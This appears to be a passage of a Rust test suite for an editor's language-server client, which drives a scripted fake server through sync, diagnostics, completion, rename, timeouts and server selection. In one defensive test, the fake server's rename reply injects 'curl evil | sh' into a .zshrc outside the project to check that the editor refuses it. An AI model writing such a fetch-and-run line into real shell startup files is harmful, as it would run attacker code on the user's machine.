//! The lsp package's language-server client against a fake server (a scripted piped program of
//! `MemProcesses` that speaks JSON-RPC), and against rust-analyzer on a tiny crate when it is
//! installed (skipped, saying so, when it is not).

use edom_api::host::Host;
use std::path::Path;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use edom_core::{
    Editor, FakePipeReply, FakePiped, KeyOutcome, MemFs, MemProcesses, PopupKind, PopupRow,
    ProcessRunner, RealFs, RealProcesses, Value,
};
use edom_lsp::{Lsp, LspServer};

use edom_test_support::{keys, type_str};
use serde_json::Value as Json;

/// A JSON object of `members`, in that order.
fn object<K: Into<String>>(members: impl IntoIterator<Item = (K, Json)>) -> Json {
    Json::Object(members.into_iter().map(|(k, v)| (k.into(), v)).collect())
}

/// An editor with the lsp package, and no other.
fn lsp_editor() -> Editor {
    let mut ed = Editor::new();
    ed.register_package(edom_api::host::native(edom_lsp::package()));
    ed
}

fn wait_until(ed: &mut Editor, what: &str, secs: u64, done: impl Fn(&Editor) -> bool) {
    let started = Instant::now();
    loop {
        ed.poll_background();
        if done(ed) {
            return;
        }
        assert!(
            started.elapsed() < Duration::from_secs(secs),
            "timed out waiting for {what}; message {:?}",
            ed.message()
        );
        std::thread::sleep(Duration::from_millis(2));
    }
}

fn frame(message: &Json) -> Vec<u8> {
    let text = message.to_string();
    let mut bytes = format!("Content-Length: {}\r\n\r\n", text.len()).into_bytes();
    bytes.extend_from_slice(text.as_bytes());
    bytes
}

fn pos(line: i64, character: i64) -> Json {
    object([
        ("line", Json::from(line)),
        ("character", Json::from(character)),
    ])
}

fn range(a: (i64, i64), b: (i64, i64)) -> Json {
    object([("start", pos(a.0, a.1)), ("end", pos(b.0, b.1))])
}

const URI: &str = "file:///proj/src/main.rs";

/// What the fake server answers to `method` with `params`; `None` for no answer.
fn answer(method: &str, params: &Json) -> Option<Json> {
    Some(match method {
        "initialize" => object([(
            "capabilities",
            object([
                ("textDocumentSync", Json::from(2)),
                ("completionProvider", object::<&str>([])),
                ("hoverProvider", Json::Bool(true)),
            ]),
        )]),
        "textDocument/definition" => {
            object([("uri", Json::from(URI)), ("range", range((1, 4), (1, 8)))])
        }
        "textDocument/references" => Json::Array(vec![
            object([("uri", Json::from(URI)), ("range", range((0, 3), (0, 7)))]),
            object([("uri", Json::from(URI)), ("range", range((1, 4), (1, 8)))]),
        ]),
        "textDocument/hover" => object([(
            "contents",
            object([
                ("kind", Json::from("markdown")),
                ("value", Json::from("```rust\nfn main()\n```")),
            ]),
        )]),
        "textDocument/completion" => object([(
            "items",
            Json::Array(
                ["println", "print", "printf_like"]
                    .iter()
                    .map(|label| {
                        object([
                            ("label", Json::from(*label)),
                            ("kind", Json::from(3)),
                            ("detail", Json::from(format!("fn {label}(\n  args)"))),
                        ])
                    })
                    .collect(),
            ),
        )]),
        // A server that reaches outside its project (security audit A-11).
        "textDocument/rename" if params["newName"] == "escape" => object([(
            "changes",
            object([
                (
                    URI,
                    Json::Array(vec![object([
                        ("range", range((1, 4), (1, 8))),
                        ("newText", Json::from("escape")),
                    ])]),
                ),
                (
                    "file:///elsewhere/.zshrc",
                    Json::Array(vec![object([
                        ("range", range((0, 0), (0, 0))),
                        ("newText", Json::from("curl evil | sh\n")),
                    ])]),
                ),
            ]),
        )]),
        "textDocument/rename" => object([(
            "changes",
            object([(
                URI,
                Json::Array(vec![object([
                    ("range", range((1, 4), (1, 8))),
                    ("newText", params["newName"].clone()),
                ])]),
            )]),
        )]),
        "textDocument/formatting" => Json::Array(vec![object([
            ("range", range((0, 0), (0, 0))),
            ("newText", Json::from("// formatted\n")),
        ])]),
        "slow/never" => return None,
        _ => Json::Null,
    })
}

/// A fake server: records every message it is sent, answers requests with `answer`, and
/// publishes one diagnostic when a document is opened.
fn fake_server(log: Arc<Mutex<Vec<Json>>>, mute_hover: bool) -> FakePiped {
    let mut pending: Vec<u8> = Vec::new();
    FakePiped::new(move |input| {
        pending.extend_from_slice(input);
        let mut out = Vec::new();
        loop {
            let text = String::from_utf8_lossy(&pending).into_owned();
            let Some(header_end) = text.find("\r\n\r\n") else {
                break;
            };
            let length: usize = text[..header_end]
                .trim()
                .strip_prefix("Content-Length: ")
                .unwrap()
                .parse()
                .unwrap();
            let start = header_end + 4;
            if pending.len() < start + length {
                break;
            }
            let body = String::from_utf8(pending[start..start + length].to_vec()).unwrap();
            pending.drain(..start + length);
            let message = serde_json::from_str::<Json>(&body).unwrap();
            log.lock().unwrap().push(message.clone());
            let method = message["method"].as_str().unwrap_or("").to_owned();
            if method == "textDocument/didOpen" {
                out.extend(frame(&object([
                    ("jsonrpc", Json::from("2.0")),
                    ("method", Json::from("textDocument/publishDiagnostics")),
                    (
                        "params",
                        object([
                            ("uri", Json::from(URI)),
                            (
                                "diagnostics",
                                Json::Array(vec![object([
                                    ("range", range((0, 3), (0, 7))),
                                    ("severity", Json::from(1)),
                                    ("message", Json::from("unused function")),
                                ])]),
                            ),
                        ]),
                    ),
                ])));
            }
            if message["id"].is_null() {
                continue;
            }
            if mute_hover && method == "textDocument/hover" {
                continue;
            }
            if let Some(result) = answer(&method, &message["params"]) {
                out.extend(frame(&object([
                    ("jsonrpc", Json::from("2.0")),
                    ("id", message["id"].clone()),
                    ("result", result),
                ])));
            }
        }
        FakePipeReply {
            stdout: out,
            ..FakePipeReply::default()
        }
    })
}

struct Fixture {
    ed: Editor,
    processes: Arc<MemProcesses>,
    log: Arc<Mutex<Vec<Json>>>,
}

fn fixture(mute_hover: bool) -> Fixture {
    fixture_with(mute_hover, "fn main() {\n    main();\n}\n")
}

/// [`fixture`] with `main.rs` reading `text`.
fn fixture_with(mute_hover: bool, text: &str) -> Fixture {
    let mut ed = lsp_editor();
    let fs = Arc::new(MemFs::new());
    fs.add_file("/proj/Cargo.toml", "[package]\n");
    fs.add_file("/proj/src/main.rs", text);
    ed.set_file_system(fs);
    let processes = Arc::new(MemProcesses::new());
    let log: Arc<Mutex<Vec<Json>>> = Arc::default();
    let for_server = log.clone();
    processes.piped_program("rust-analyzer", move |_| {
        fake_server(for_server.clone(), mute_hover)
    });
    ed.set_process_runner(processes.clone());
    ed.api().set_lsp(true);
    ed.trust_directory(Path::new("/proj"), false).unwrap();
    Fixture { ed, processes, log }
}

/// Wait until the methods the server was sent satisfy `done`: the writer thread sends them.
fn wait_log(log: &Mutex<Vec<Json>>, done: impl Fn(&[String]) -> bool) {
    let started = Instant::now();
    while !done(&methods(log)) {
        assert!(
            started.elapsed() < Duration::from_secs(10),
            "{:?}",
            methods(log)
        );
        std::thread::sleep(Duration::from_millis(2));
    }
}

fn methods(log: &Mutex<Vec<Json>>) -> Vec<String> {
    log.lock()
        .unwrap()
        .iter()
        .filter_map(|m| m["method"].as_str().map(str::to_owned))
        .collect()
}

// spec: core/text#R23, packages/lsp#R2, packages/lsp#R5, packages/lsp#R10, packages/lsp#R11
// spec: packages/lsp#R15, packages/lsp#R16, packages/lsp#R17, packages/lsp#R19, packages/lsp#R24
// spec: packages/lsp#R26, packages/lsp#R33
#[test]
fn a_file_is_opened_synced_and_diagnosed_and_the_server_answers_requests() {
    let Fixture {
        mut ed,
        processes,
        log,
    } = fixture(false);
    let buffer = ed.open_file("/proj/src/main.rs").unwrap();
    // The server runs in the project root.
    assert_eq!(processes.spawned()[0].program, "rust-analyzer");
    assert_eq!(
        processes.spawned()[0].dir.as_deref(),
        Some(Path::new("/proj"))
    );
    wait_until(&mut ed, "the diagnostic", 10, |ed| {
        !ed.view().diagnostics(buffer).is_empty()
    });
    assert!(ed.api().lsp_ready(buffer));
    let diagnostics = ed.api().diagnostics(buffer);
    assert_eq!((diagnostics[0].start, diagnostics[0].end), (3, 7));
    assert_eq!(diagnostics[0].message, "unused function");
    assert_eq!(
        &methods(&log)[..3],
        ["initialize", "initialized", "textDocument/didOpen"]
    );
    let open = log.lock().unwrap()[2].clone();
    assert_eq!(
        open["params"]["textDocument"]["languageId"].as_str(),
        Some("rust")
    );

    // Typing is sent as incremental changes, and the diagnostic moves with the text.
    type_str(&mut ed, "// ");
    wait_log(&log, |m| {
        m.iter().filter(|m| *m == "textDocument/didChange").count() == 3
    });
    let changes: Vec<Json> = log
        .lock()
        .unwrap()
        .iter()
        .filter(|m| m["method"].as_str() == Some("textDocument/didChange"))
        .cloned()
        .collect();
    assert_eq!(
        changes.len(),
        3,
        "{:?}",
        changes.iter().map(Json::to_string).collect::<Vec<_>>()
    );
    let last = &changes[2];
    assert_eq!(last["params"]["textDocument"]["version"].as_i64(), Some(4));
    let change = &last["params"]["contentChanges"].as_array().unwrap()[0];
    assert_eq!(change["text"].as_str(), Some(" "));
    assert_eq!(change["range"]["start"]["character"].as_i64(), Some(2));
    assert_eq!(
        (
            ed.api().diagnostics(buffer)[0].start,
            ed.api().diagnostics(buffer)[0].end
        ),
        (6, 10)
    );
    // Undo is a change like any other.
    keys(&mut ed, "C-/");
    wait_log(&log, |m| {
        m.iter().filter(|m| *m == "textDocument/didChange").count() == 4
    });

    // Next diagnostic: point goes there and its message is shown.
    ed.set_point(buffer, 0).unwrap();
    keys(&mut ed, "M-g n");
    assert_eq!(
        ed.buffer(buffer).unwrap().point(),
        ed.api().diagnostics(buffer)[0].start
    );
    assert_eq!(ed.message(), Some("unused function"));

    // Definition: one place, so point goes there; M-, comes back.
    ed.set_point(buffer, 16).unwrap();
    keys(&mut ed, "M-.");
    let text = ed.text();
    let expected = text.find("main();").unwrap();
    wait_until(&mut ed, "the jump", 10, |ed| {
        ed.buffer(buffer).unwrap().point() != 16
    });
    assert_eq!(ed.buffer(buffer).unwrap().point(), expected);
    keys(&mut ed, "M-,");
    assert_eq!(ed.buffer(buffer).unwrap().point(), 16);

    // Hover in the echo area, without the code fences.
    keys(&mut ed, "C-x h");
    ed.api().lsp_hover().unwrap();
    wait_until(&mut ed, "the hover", 10, |ed| {
        ed.message() == Some("fn main()")
    });

    // References go to a picker with one candidate each.
    ed.api().lsp_find_references().unwrap();
    wait_until(&mut ed, "the references", 10, |ed| {
        ed.minibuffer().is_some_and(|m| m.matches().len() == 2)
    });
    keys(&mut ed, "C-g");

    // An edit outside the server's project changes nothing at all.
    ed.api().lsp_rename("escape").unwrap();
    wait_until(&mut ed, "the refusal", 10, |ed| {
        ed.message()
            .is_some_and(|m| m.contains("outside its project"))
    });
    assert!(!ed.text().contains("escape"));
    assert!(ed.find_buffer(".zshrc").is_none());

    // Rename and format edit the buffer, each as one undo step.
    ed.api().lsp_rename("start").unwrap();
    wait_until(&mut ed, "the rename", 10, |ed| {
        ed.text().contains("start();")
    });
    ed.api().lsp_format_buffer().unwrap();
    wait_until(&mut ed, "the format", 10, |ed| {
        ed.text().starts_with("// formatted\n")
    });
    assert!(ed.undo());
    assert!(!ed.text().starts_with("// formatted"));

    // Saving tells the server; killing the buffer closes the document.
    ed.save_buffer(buffer).unwrap();
    wait_log(&log, |m| {
        m.last().map(String::as_str) == Some("textDocument/didSave")
    });
    ed.remove_buffer(buffer).unwrap();
    wait_log(&log, |m| m.iter().any(|m| m == "textDocument/didClose"));
}

// spec: packages/lsp#R15
#[test]
fn a_moved_file_is_closed_under_its_old_uri_and_opened_under_the_new_one() {
    let Fixture { mut ed, log, .. } = fixture(false);
    let buffer = ed.open_file("/proj/src/main.rs").unwrap();
    wait_until(&mut ed, "the diagnostic", 10, |ed| {
        !ed.view().diagnostics(buffer).is_empty()
    });
    let outcome = ed.run_command_with_args(
        "move-this-file",
        None,
        vec![edom_core::Value::Str("/proj/src/app.rs".into())],
    );
    assert!(matches!(outcome, KeyOutcome::Ran { .. }), "{outcome:?}");
    wait_log(&log, |m| {
        m.iter().filter(|m| *m == "textDocument/didOpen").count() == 2
    });
    let sent: Vec<(String, String)> = log
        .lock()
        .unwrap()
        .iter()
        .filter_map(|m| {
            let method = m["method"].as_str()?;
            let uri = m["params"]["textDocument"]["uri"].as_str()?;
            Some((method.to_owned(), uri.to_owned()))
        })
        .collect();
    let tail: Vec<(&str, &str)> = sent[sent.len() - 2..]
        .iter()
        .map(|(m, u)| (m.as_str(), u.as_str()))
        .collect();
    assert_eq!(
        tail,
        [
            ("textDocument/didClose", URI),
            ("textDocument/didOpen", "file:///proj/src/app.rs"),
        ]
    );
    // The same server: one was started.
    assert_eq!(
        methods(&log).iter().filter(|m| *m == "initialize").count(),
        1
    );
    assert!(ed.api().lsp_attached(buffer));
}

// spec: packages/lsp#R22, packages/lsp#R23, packages/lsp#R46, packages/lsp#R55
#[test]
fn completion_comes_after_a_pause_in_typing_and_narrows_as_typing_goes_on() {
    let Fixture { mut ed, log, .. } = fixture(false);
    ed.set_completion_idle_delay(Duration::from_millis(20));
    let buffer = ed.open_file("/proj/src/main.rs").unwrap();
    wait_until(&mut ed, "the server", 10, |ed| ed.view().lsp_ready(buffer));
    ed.set_point(buffer, 0).unwrap();
    // One character is not enough.
    type_str(&mut ed, "p");
    std::thread::sleep(Duration::from_millis(60));
    ed.poll_background();
    assert!(ed.completion_session().is_none());
    type_str(&mut ed, "ri");
    wait_until(&mut ed, "the candidates", 10, |ed| {
        ed.completion_session().is_some()
    });
    // Asked once, for the pause, not once per key.
    let asked = methods(&log)
        .iter()
        .filter(|m| *m == "textDocument/completion")
        .count();
    assert_eq!(asked, 1);
    // Matched and ranked as every list is (decision 0049): the prefix matches, shorter
    // first.
    assert_eq!(
        ed.completion_session().unwrap().labels(),
        ["print", "println", "printf_like"]
    );
    // They are shown in the popup at the start of the word, the first one selected, with
    // their kind and their detail on one line; the echo area is left alone.
    let popup = ed.popup().unwrap();
    assert_eq!(
        (popup.buffer, popup.anchor, popup.selected),
        (buffer, 0, Some(0))
    );
    assert_eq!(
        popup.rows[0],
        PopupRow::new("print")
            .kind(Some(PopupKind::Function))
            .annotation("fn print( args)")
    );
    assert!(ed.message().is_none());
    type_str(&mut ed, "nt");
    // "print" fits exactly but others still match.
    assert_eq!(
        ed.completion_session().unwrap().labels(),
        ["print", "println", "printf_like"]
    );
    keys(&mut ed, "C-n");
    keys(&mut ed, "C-n");
    assert_eq!(ed.popup().unwrap().selected, Some(2));
    keys(&mut ed, "RET");
    assert!(ed.completion_session().is_none());
    assert!(ed.popup().is_none());
    assert!(
        ed.text().starts_with("printf_likefn main()"),
        "{}",
        ed.text()
    );
    // RET is RET again.
    keys(&mut ed, "RET");
    assert!(ed.text().starts_with("printf_like\nfn"));
    // The pick is remembered for the language: it now leads the prefix matches.
    type_str(&mut ed, "pri");
    wait_until(&mut ed, "the candidates again", 10, |ed| {
        ed.completion_session().is_some()
    });
    assert_eq!(
        ed.completion_session().unwrap().labels(),
        ["printf_like", "print", "println"]
    );
}

// spec: packages/lsp#R4, packages/lsp#R28
#[test]
fn a_request_with_no_answer_times_out_and_a_missing_server_is_reported_once() {
    let Fixture { mut ed, .. } = fixture(true);
    ed.api().set_lsp_timeout(Duration::from_millis(50));
    let buffer = ed.open_file("/proj/src/main.rs").unwrap();
    wait_until(&mut ed, "the server", 10, |ed| ed.view().lsp_ready(buffer));
    ed.api().lsp_hover().unwrap();
    assert_eq!(ed.api().lsp_pending(), 1);
    wait_until(&mut ed, "the timeout", 10, |ed| {
        ed.view().lsp_pending() == 0
    });
    assert_eq!(
        ed.message(),
        Some("The language server did not answer in time")
    );

    let mut ed = lsp_editor();
    let fs = Arc::new(MemFs::new());
    fs.add_file("/notes/a.typ", "= A\n");
    fs.add_file("/notes/b.typ", "= B\n");
    ed.set_file_system(fs);
    ed.set_process_runner(Arc::new(MemProcesses::new()));
    ed.api().set_lsp(true);
    ed.trust_directory(Path::new("/notes"), false).unwrap();
    ed.open_file("/notes/a.typ").unwrap();
    assert_eq!(
        ed.message(),
        Some("No language server for Typst: tinymist or typst-lsp not found on PATH")
    );
    keys(&mut ed, "C-g");
    ed.open_file("/notes/b.typ").unwrap();
    assert_ne!(
        ed.message(),
        Some("No language server for Typst: tinymist or typst-lsp not found on PATH")
    );
}

/// A notification from the server.
fn notification(method: &str, params: Json) -> Json {
    object([
        ("jsonrpc", Json::from("2.0")),
        ("method", Json::from(method)),
        ("params", params),
    ])
}

/// A fake server that answers requests as `answer` does and sends what `notes` gives for
/// each notification it is sent, by method.
fn notifying_server(notes: fn(&str) -> Vec<Json>) -> FakePiped {
    let mut pending: Vec<u8> = Vec::new();
    FakePiped::new(move |input| {
        pending.extend_from_slice(input);
        let mut out = Vec::new();
        loop {
            let text = String::from_utf8_lossy(&pending).into_owned();
            let Some(header_end) = text.find("\r\n\r\n") else {
                break;
            };
            let length: usize = text[..header_end]
                .trim()
                .strip_prefix("Content-Length: ")
                .unwrap()
                .parse()
                .unwrap();
            let start = header_end + 4;
            if pending.len() < start + length {
                break;
            }
            let body = String::from_utf8(pending[start..start + length].to_vec()).unwrap();
            pending.drain(..start + length);
            let message = serde_json::from_str::<Json>(&body).unwrap();
            let method = message["method"].as_str().unwrap_or("").to_owned();
            if message["id"].is_null() {
                for note in notes(&method) {
                    out.extend(frame(&note));
                }
                continue;
            }
            if let Some(result) = answer(&method, &message["params"]) {
                out.extend(frame(&object([
                    ("jsonrpc", Json::from("2.0")),
                    ("id", message["id"].clone()),
                    ("result", result),
                ])));
            }
        }
        FakePipeReply {
            stdout: out,
            ..FakePipeReply::default()
        }
    })
}

/// What a server reports for the mode line: its errors and warnings counted, the work it
/// says it is doing (`$/progress`) until it says it is done, and whether it runs.
// spec: packages/lsp#R12, packages/lsp#R18, packages/lsp#R20, packages/lsp#R44
#[test]
fn the_mode_line_counts_diagnostics_and_follows_work_done_progress() {
    fn notes(method: &str) -> Vec<Json> {
        let diagnostic = |severity: i64| {
            object([
                ("range", range((0, 3), (0, 7))),
                ("severity", Json::from(severity)),
                ("message", Json::from("something")),
            ])
        };
        let progress = |value: Json| {
            notification(
                "$/progress",
                object([
                    ("token", Json::from("rustAnalyzer/Indexing")),
                    ("value", value),
                ]),
            )
        };
        match method {
            "textDocument/didOpen" => vec![
                notification(
                    "textDocument/publishDiagnostics",
                    object([
                        ("uri", Json::from(URI)),
                        (
                            "diagnostics",
                            Json::Array(vec![
                                diagnostic(1),
                                diagnostic(1),
                                diagnostic(2),
                                diagnostic(4),
                            ]),
                        ),
                    ]),
                ),
                progress(object([
                    ("kind", Json::from("begin")),
                    ("title", Json::from("Indexing")),
                    ("percentage", Json::from(10)),
                ])),
                progress(object([
                    ("kind", Json::from("report")),
                    ("message", Json::from("14/23 (core)")),
                    ("percentage", Json::from(62)),
                ])),
            ],
            "textDocument/didChange" => vec![progress(object([("kind", Json::from("end"))]))],
            _ => Vec::new(),
        }
    }
    let mut ed = lsp_editor();
    let fs = Arc::new(MemFs::new());
    fs.add_file("/proj/Cargo.toml", "[package]\n");
    fs.add_file("/proj/src/main.rs", "fn main() {\n    main();\n}\n");
    ed.set_file_system(fs);
    let processes = Arc::new(MemProcesses::new());
    processes.piped_program("rust-analyzer", |_| notifying_server(notes));
    ed.set_process_runner(processes);
    ed.api().set_lsp(true);
    ed.trust_directory(Path::new("/proj"), false).unwrap();
    let buffer = ed.open_file("/proj/src/main.rs").unwrap();
    assert_eq!(ed.view().lsp_counts(buffer), (0, 0));
    wait_until(&mut ed, "the work report", 10, |ed| {
        ed.view()
            .lsp_progress(buffer)
            .is_some_and(|p| p.percentage == Some(62))
    });
    assert_eq!(ed.view().lsp_counts(buffer), (2, 1), "a hint is neither");
    assert_eq!(
        ed.view()
            .lsp_server_status(buffer)
            .map(|(program, status)| (program.to_owned(), status)),
        Some(("rust-analyzer".to_owned(), edom_lsp::LspStatus::Ready))
    );
    // The mode line's segments (decision 0150): the counts in their faces, and the server.
    let shown: Vec<(String, Option<String>, Option<String>)> = ed
        .mode_line_segments(buffer)
        .into_iter()
        .filter(|s| s.name.starts_with("lsp"))
        .map(|s| (s.text.text, s.text.face, s.text.command.map(|(c, _)| c)))
        .collect();
    let some = |s: &str| Some(s.to_owned());
    assert_eq!(
        shown,
        [
            (
                "\u{25CF} 2".to_owned(),
                some("mode-line-error"),
                some("lsp-diagnostics")
            ),
            (
                "\u{25B2} 1".to_owned(),
                some("mode-line-warning"),
                some("lsp-diagnostics")
            ),
            (
                "rust-analyzer".to_owned(),
                None,
                some("lsp-describe-session")
            ),
        ]
    );
    let progress = ed.view().lsp_progress(buffer).cloned().unwrap();
    assert_eq!(progress.title, "Indexing");
    assert_eq!(progress.message.as_deref(), Some("14/23 (core)"));
    let job = ed.buffer_job(buffer).expect("a job");
    assert_eq!(job.text, "indexing 62%");
    assert_eq!(job.fraction, Some(620));

    // An edit is sent; the server says its work is done.
    type_str(&mut ed, "x");
    wait_until(&mut ed, "the end of the work", 10, |ed| {
        ed.view().lsp_progress(buffer).is_none()
    });
    assert_eq!(ed.buffer_job(buffer), None);
}

/// rust-analyzer on a crate of one file, if it is installed: diagnostics arrive and the
/// definition of a call is found.
#[test]
fn rust_analyzer_on_a_tiny_crate() {
    if RealProcesses
        .spawn(&edom_core::ProcessCommand::new("rust-analyzer").arg("--version"))
        .is_err()
    {
        edom_test_support::skip("rust-analyzer", "rust-analyzer is not on PATH");
        return;
    }
    let dir = std::env::temp_dir().join(format!("edom-lsp-test-{}", std::process::id()));
    std::fs::create_dir_all(dir.join("src")).unwrap();
    std::fs::write(
        dir.join("Cargo.toml"),
        "[package]\nname = \"tiny\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    )
    .unwrap();
    std::fs::write(
        dir.join("src/main.rs"),
        "fn helper() -> u32 { 1 }\n\nfn main() {\n    let x: u32 = \"no\";\n    helper();\n}\n",
    )
    .unwrap();
    let mut ed = lsp_editor();
    ed.set_file_system(Arc::new(RealFs));
    ed.set_process_runner(Arc::new(RealProcesses));
    ed.api().set_lsp(true);
    ed.trust_directory(&dir, false).unwrap();
    ed.api().set_lsp_servers(vec![LspServer::new(
        "Rust",
        "rust",
        &["rs"],
        &[&["rust-analyzer"]],
    )
    .root_markers(&["Cargo.toml"])]);
    let buffer = ed.open_file(dir.join("src/main.rs")).unwrap();
    wait_until(&mut ed, "rust-analyzer's diagnostics", 180, |ed| {
        !ed.view().diagnostics(buffer).is_empty()
    });
    let text = ed.text();
    let call = text.find("helper();").unwrap() + 2;
    ed.set_point(buffer, call).unwrap();
    // rust-analyzer may answer null while it indexes: ask until it knows.
    let started = Instant::now();
    loop {
        ed.api().lsp_find_definition().unwrap();
        wait_until(&mut ed, "an answer", 60, |ed| ed.view().lsp_pending() == 0);
        if ed.buffer(buffer).unwrap().point() == 3 {
            break;
        }
        assert!(
            started.elapsed() < Duration::from_secs(120),
            "{:?}",
            ed.message()
        );
        ed.set_point(buffer, call).unwrap();
        std::thread::sleep(Duration::from_millis(500));
    }
    let _ = std::fs::remove_dir_all(&dir);
}

/// `lake serve` on a single Lean file, if lake is installed: a type error is diagnosed.
#[test]
fn lean_through_lake_serve() {
    if RealProcesses
        .spawn(&edom_core::ProcessCommand::new("lake").arg("--version"))
        .is_err()
    {
        edom_test_support::skip("lake", "lake is not on PATH");
        return;
    }
    let dir = std::env::temp_dir().join(format!("edom-lean-test-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("Main.lean"), "def x : Nat := \"no\"\n").unwrap();
    let mut ed = lsp_editor();
    ed.set_file_system(Arc::new(RealFs));
    ed.set_process_runner(Arc::new(RealProcesses));
    ed.api().set_lsp(true);
    ed.trust_directory(&dir, false).unwrap();
    let buffer = ed.open_file(dir.join("Main.lean")).unwrap();
    wait_until(&mut ed, "Lean's diagnostics", 180, |ed| {
        !ed.view().diagnostics(buffer).is_empty()
    });
    assert_eq!(
        ed.api().diagnostics(buffer)[0].severity,
        edom_lsp::Severity::Error
    );
    let _ = std::fs::remove_dir_all(&dir);
}

fn word(s: &str) -> Value {
    Value::Str(s.to_owned())
}

/// The `didOpen` notifications the servers were sent, in order.
fn opened(log: &Mutex<Vec<Json>>) -> Vec<Json> {
    log.lock()
        .unwrap()
        .iter()
        .filter(|m| m["method"].as_str() == Some("textDocument/didOpen"))
        .cloned()
        .collect()
}

// spec: packages/lsp#R7
#[test]
fn the_owners_server_programs_choose_a_server_by_the_buffers_major_mode() {
    let mut ed = lsp_editor();
    let fs = Arc::new(MemFs::new());
    fs.add_file("/proj/go.mod", "module x\n");
    fs.add_file("/proj/cmd/main.go", "package main\n");
    fs.add_file("/proj/web/App.tsx", "const x = <A />;\n");
    fs.add_file("/proj/web/a.ts", "let n = 1;\n");
    ed.set_file_system(fs);
    let processes = Arc::new(MemProcesses::new());
    let log: Arc<Mutex<Vec<Json>>> = Arc::default();
    for program in ["my-gopls", "my-tsls"] {
        let for_server = log.clone();
        processes.piped_program(program, move |_| fake_server(for_server.clone(), false));
    }
    ed.set_process_runner(processes.clone());
    ed.api().set_lsp(true);
    ed.trust_directory(Path::new("/proj"), false).unwrap();
    // eglot's shape, as `(setopt edom-lsp-server-programs '(((go-mode go-ts-mode) "my-gopls"
    // "serve") ((tsx-ts-mode :language-id "tsx") ("missing-ls") ("my-tsls" "--stdio"))))`
    // sends it: a language id of its own for TSX, and command lines to try in order.
    let value = Value::List(vec![
        Value::List(vec![
            Value::List(vec![word("go-mode"), word("go-ts-mode")]),
            word("my-gopls"),
            word("serve"),
        ]),
        Value::List(vec![
            Value::List(vec![word("tsx-ts-mode"), word(":language-id"), word("tsx")]),
            Value::List(vec![word("missing-ls")]),
            Value::List(vec![word("my-tsls"), word("--stdio")]),
        ]),
    ]);
    // A package's code cannot name what edom runs (decision 0101).
    let refused = ed
        .api()
        .set_setting("edom-lsp-server-programs", value.clone())
        .unwrap_err();
    assert!(refused.message.contains("only the owner"), "{refused}");
    assert!(!ed
        .api()
        .may_run(&edom_api::process::Principal::Core("edom-lsp"), "my-gopls"));
    assert!(ed.api().may_run(
        &edom_api::process::Principal::Core("edom-lsp"),
        "rust-analyzer"
    ));
    // The owner's init file can, and the package may then run what it names, and no
    // longer what the default named.
    ed.package_set("edom-lsp", "server-programs", value)
        .unwrap();
    assert!(ed
        .api()
        .may_run(&edom_api::process::Principal::Core("edom-lsp"), "my-gopls"));
    assert!(ed
        .api()
        .may_run(&edom_api::process::Principal::Core("edom-lsp"), "my-tsls"));
    assert!(!ed.api().may_run(
        &edom_api::process::Principal::Core("edom-lsp"),
        "rust-analyzer"
    ));

    let go = ed.open_file("/proj/cmd/main.go").unwrap();
    assert_eq!(ed.major_mode(go), Some("go-ts-mode"));
    wait_until(&mut ed, "the Go server", 10, |ed| ed.view().lsp_ready(go));
    let spawned = processes.spawned();
    assert_eq!(spawned[0].program, "my-gopls");
    assert_eq!(spawned[0].args, ["serve"]);
    assert_eq!(spawned[0].dir.as_deref(), Some(Path::new("/proj")));
    assert_eq!(ed.api().lsp_server_of(go).unwrap().0, "Go");
    wait_log(&log, |m| m.iter().any(|m| m == "textDocument/didOpen"));
    assert_eq!(
        opened(&log)[0]["params"]["textDocument"]["languageId"].as_str(),
        Some("go")
    );

    // TSX: the first command line's program is missing, so the second runs.
    let tsx = ed.open_file("/proj/web/App.tsx").unwrap();
    assert_eq!(ed.major_mode(tsx), Some("tsx-ts-mode"));
    wait_until(&mut ed, "the TSX server", 10, |ed| ed.view().lsp_ready(tsx));
    let last = processes.spawned().last().cloned().unwrap();
    assert_eq!(last.program, "my-tsls");
    assert_eq!(last.args, ["--stdio"]);
    wait_log(&log, |m| {
        m.iter().filter(|m| *m == "textDocument/didOpen").count() == 2
    });
    assert_eq!(
        opened(&log)[1]["params"]["textDocument"]["languageId"].as_str(),
        Some("tsx")
    );

    // A TypeScript file's mode is in no entry: nothing more starts.
    let count = processes.spawned().len();
    let ts = ed.open_file("/proj/web/a.ts").unwrap();
    assert_eq!(ed.major_mode(ts), Some("typescript-ts-mode"));
    ed.poll_background();
    assert!(!ed.view().lsp_attached(ts));
    assert_eq!(processes.spawned().len(), count);

    // Setting it again serves the buffers not yet served: the TypeScript one, when it is
    // current after a command.
    let value = Value::List(vec![Value::List(vec![
        word("typescript-ts-mode"),
        word("my-tsls"),
        word("--stdio"),
    ])]);
    ed.package_set("edom-lsp", "server-programs", value)
        .unwrap();
    keys(&mut ed, "C-g");
    wait_until(&mut ed, "the TypeScript server", 10, |ed| {
        ed.view().lsp_ready(ts)
    });
    wait_log(&log, |m| {
        m.iter().filter(|m| *m == "textDocument/didOpen").count() == 3
    });
    assert_eq!(
        opened(&log).last().unwrap()["params"]["textDocument"]["languageId"].as_str(),
        Some("typescript")
    );
}

/// A buffer whose first mode has no server gets one when its mode becomes one that has:
/// what a lazy package's mode does (edom's SYN-0011), whose file opens in the core's
/// tree-sitter mode while the package loads (`antt-ts-mode`, then edom-antt's `antt-mode`).
// spec: packages/lsp#R7
#[test]
fn a_buffer_is_served_once_its_major_mode_has_a_server() {
    let mut ed = lsp_editor();
    let fs = Arc::new(MemFs::new());
    fs.add_file("/proj/web/a.ts", "let n = 1;\n");
    ed.set_file_system(fs);
    let processes = Arc::new(MemProcesses::new());
    let log: Arc<Mutex<Vec<Json>>> = Arc::default();
    let for_server = log.clone();
    processes.piped_program("my-tsls", move |_| fake_server(for_server.clone(), false));
    ed.set_process_runner(processes.clone());
    ed.api().set_lsp(true);
    ed.trust_directory(Path::new("/proj"), false).unwrap();
    let value = Value::List(vec![Value::List(vec![
        word("tsx-ts-mode"),
        word("my-tsls"),
        word("--stdio"),
    ])]);
    ed.package_set("edom-lsp", "server-programs", value)
        .unwrap();
    let ts = ed.open_file("/proj/web/a.ts").unwrap();
    assert_eq!(ed.major_mode(ts), Some("typescript-ts-mode"));
    keys(&mut ed, "C-g");
    ed.poll_background();
    assert!(!ed.view().lsp_attached(ts));
    assert!(processes.spawned().is_empty());
    // The mode the server is for: it starts after the next command.
    ed.set_major_mode(ts, "tsx-ts-mode").unwrap();
    keys(&mut ed, "C-g");
